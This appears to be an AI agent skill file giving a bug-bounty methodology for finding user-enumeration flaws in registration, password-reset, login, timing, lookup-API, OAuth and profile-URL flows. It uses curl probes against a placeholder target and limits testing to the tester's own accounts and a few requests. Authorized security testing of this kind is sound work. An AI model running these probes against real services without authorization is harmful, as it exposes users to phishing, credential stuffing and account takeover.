---
name: user-enum
description: "Invoke this skill when the task is finding user enumeration vulnerabilities on an authorized target: registration, login, password reset, and account recovery flows that reveal whether a specific email address, phone number, or username belongs to a registered user; timing-based enumeration; API lookup endpoints that confirm account existence; and rate-limiting absence that enables mass enumeration. Used as a precursor to PII exposure, credential stuffing surface mapping, and account takeover chains. Bug bounty and authorized engagement use only."
---

# User Enumeration (Email, Phone, Username)

Under an **authorized** engagement, find authentication flow vulnerabilities that allow an attacker to determine whether a given email address, phone number, or username is registered — without having valid credentials. User enumeration is the foundation for targeted phishing, credential stuffing, and account takeover chains. It is a standalone Medium finding in most bug bounty programs, and a High when it exposes phone numbers or emails that the platform treats as private (e.g., the user signed up with a phone number and the app never publicly displays it). Never enumerate real users beyond the minimum proof needed.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Testing with email addresses you own or created for the test | Enumerating real users' email addresses or phone numbers |
| Probing up to 5 requests with known-valid vs. known-invalid inputs to confirm different responses | Sending volume requests to map registered users at scale |
| Demonstrating rate-limit absence with 3-5 sequential requests | Running automated wordlists against enumeration endpoints |
| Reporting the response difference as evidence | Using confirmed email/phone mappings for any further purpose |

Stop as soon as you have one clear example of a valid vs. invalid response difference. That is the finding.

## Phase 1: Registration endpoint enumeration

```bash
# Test: does registration reveal whether an email is already taken?
# Use an email you know is registered vs. one you know is not

# Known-registered email (use your own test account's email)
curl -s -X POST "https://target.example.com/api/auth/register" \
  -H "Content-Type: application/json" \
  -d '{"email": "your-registered@test.com", "password": "Test1234!"}' | jq .
# Record: HTTP status, error message, response body

# Known-unregistered email
curl -s -X POST "https://target.example.com/api/auth/register" \
  -H "Content-Type: application/json" \
  -d '{"email": "definitely-not-registered-xyz123@test.com", "password": "Test1234!"}' | jq .

# Compare:
# "Email already in use" vs. "Registration successful" → enumeration
# HTTP 409 vs. HTTP 200 → enumeration via status code
# Response body differs → enumeration

# Username enumeration
curl -s -X POST "https://target.example.com/api/auth/register" \
  -d '{"username": "admin", "email": "new@test.com", "password": "Test1234!"}' | jq .
# "Username taken" for 'admin' vs. success for random username → username enumeration
```

## Phase 2: Password reset enumeration

```bash
# Most high-value enumeration vector — often exposes registered emails/phones

# Valid email (your test account)
response_valid=$(curl -s -X POST "https://target.example.com/api/auth/forgot-password" \
  -H "Content-Type: application/json" \
  -d '{"email": "your-registered@test.com"}')

# Invalid email (not registered)
response_invalid=$(curl -s -X POST "https://target.example.com/api/auth/forgot-password" \
  -H "Content-Type: application/json" \
  -d '{"email": "not-registered-xyz789@test.com"}')

echo "Valid: $response_valid"
echo "Invalid: $response_invalid"

# Vulnerable patterns:
# Valid: "Password reset email sent to your-registered@test.com"
# Invalid: "No account found with that email address"
# → Direct confirmation of account existence

# Secure pattern (what should happen):
# Both: "If this email is registered, you will receive a reset link"
# → No difference = not enumerable

# Phone number reset
curl -s -X POST "https://target.example.com/api/auth/forgot-password" \
  -d '{"phone": "+6281234567890"}' | jq .
# "SMS sent" vs. "Phone not registered" → phone enumeration
```

## Phase 3: Login error message enumeration

```bash
# Does the login endpoint distinguish "wrong password" from "no account"?

# Valid email, wrong password
curl -s -X POST "https://target.example.com/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"email": "your-registered@test.com", "password": "WrongPassword123!"}' | jq .

# Invalid email, any password
curl -s -X POST "https://target.example.com/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"email": "not-registered-xyz789@test.com", "password": "WrongPassword123!"}' | jq .

# Vulnerable:
# Valid email: "Invalid password" / HTTP 401
# Invalid email: "Account not found" / HTTP 404
# → Distinct error messages confirm enumeration

# HTTP status code enumeration (even with same message)
# Check: status 401 vs. 404 vs. 400 for valid vs. invalid accounts
```

## Phase 4: Timing-based enumeration

```bash
# Even with identical response bodies, timing differences can reveal valid accounts
# (bcrypt/argon2 hash comparison takes ~100ms; non-existent accounts fail faster)

# Measure response time for valid email
time curl -s -X POST "https://target.example.com/api/auth/login" \
  -d '{"email": "your-registered@test.com", "password": "WrongPassword"}' > /dev/null

# Measure for invalid email
time curl -s -X POST "https://target.example.com/api/auth/login" \
  -d '{"email": "not-registered-xyz789@test.com", "password": "WrongPassword"}' > /dev/null

# Repeat 5 times and compare averages
# Valid: ~200ms (password hash computed) vs. Invalid: ~5ms (early return) → timing enumeration
# Difference > 50ms consistently = reportable timing oracle

# More precise timing measurement
for i in $(seq 1 5); do
  curl -s -w "%{time_total}\n" -o /dev/null -X POST "https://target.example.com/api/auth/login" \
    -H "Content-Type: application/json" \
    -d '{"email": "your-registered@test.com", "password": "wrong"}'
done
```

## Phase 5: API lookup endpoints

```bash
# "Check if email/phone is available" endpoints (pre-registration)
curl -s "https://target.example.com/api/auth/check-email?email=your-registered@test.com" | jq .
# {"available": false} → confirms email is registered

curl -s "https://target.example.com/api/auth/check-username?username=john" | jq .
# {"taken": true} → username enumeration

# "Find by phone" / "Find by email" features
curl -s -X POST "https://target.example.com/api/users/lookup" \
  -H "Cookie: session=<your-session>" \
  -d '{"phone": "+6281234567890"}' | jq .
# {"user": {"name": "John", "id": "123"}} → phone-to-identity enumeration

# "Invite" endpoint: does it confirm whether an email is already a member?
curl -s -X POST "https://target.example.com/api/team/invite" \
  -H "Cookie: session=<your-session>" \
  -d '{"email": "your-registered@test.com"}' | jq .
# "User already a member" vs. "Invitation sent" → membership enumeration
```

## Phase 6: Rate limit absence check

```bash
# Send 5 requests in quick succession — confirm no lockout or CAPTCHA
for i in $(seq 1 5); do
  status=$(curl -s -o /dev/null -w "%{http_code}" -X POST "https://target.example.com/api/auth/forgot-password" \
    -H "Content-Type: application/json" \
    -d "{\"email\": \"test${i}@example.com\"}")
  echo "Request $i: HTTP $status"
  sleep 0.5
done

# If all return 200/same code with no CAPTCHA challenge → no rate limiting
# Report: enumeration endpoint + no rate limit = mass enumeration risk
# Do NOT actually enumerate — 5 requests proves the absence of rate limiting
```

## Phase 7: OAuth and SSO enumeration

```bash
# "Sign in with Google/Facebook" flows — does the app reveal if an email is registered?
# After OAuth callback: does the app say "Link your existing account" (registered) vs. "Create account" (new)?
# Check the redirect/callback response for user-state-revealing messages

# SAML/SSO: does the IdP selection page reveal which emails are in the system?
curl -s "https://target.example.com/sso/check-domain?email=test@target-company.com" | jq .
```

## Phase 8: Username/email in public profile URLs

```bash
# Check if sequential user IDs expose account existence
curl -sI "https://target.example.com/users/1001" | grep "^HTTP\|Location"  # 200 = exists
curl -sI "https://target.example.com/users/9999999" | grep "^HTTP"          # 404 = not exists

# Username enumeration via public profiles
curl -sI "https://target.example.com/u/admin" | grep "^HTTP"
curl -sI "https://target.example.com/u/xyz_does_not_exist_abc" | grep "^HTTP"
# 200 vs. 404 → username enumeration via URL
```

## Severity escalation: when enumeration becomes Critical

| Scenario | Severity | Why |
|----------|---------|-----|
| Email enumeration on a public registration form | Low–Medium | Emails are semi-public |
| Phone number enumeration (phone not publicly displayed) | Medium–High | Reveals private contact info |
| Email + name + avatar leaked via "find user" endpoint | High | Directly exposes PII |
| No rate limit on enumeration endpoint | +1 severity tier | Enables mass enumeration |
| Enumeration chains into account takeover (password reset) | Critical | Full chain finding |

## Tools

| Tool | Use | Notes |
|------|-----|-------|
| curl | Manual request with timing measurement | Always available |
| ffuf | Rate limit testing (send N requests) | Use `--rate 5` maximum |
| nuclei | User enumeration template scanning | `nuclei -t vulnerabilities/` |

## Completion self-check

- [ ] Registration, password reset, and login endpoints were each tested for response differences.
- [ ] Response body, HTTP status code, and response time were all compared (all three can enumerate).
- [ ] API-level lookup endpoints (/check-email, /lookup) were identified and tested.
- [ ] Rate limiting was verified (5 sequential requests) on each enumeration vector.
- [ ] OAuth/SSO flows were checked for account-state disclosure.
- [ ] Public profile URL patterns were tested for sequential ID and username existence disclosure.
- [ ] Evidence is one clear example of valid-vs-invalid response difference; no real users were enumerated.
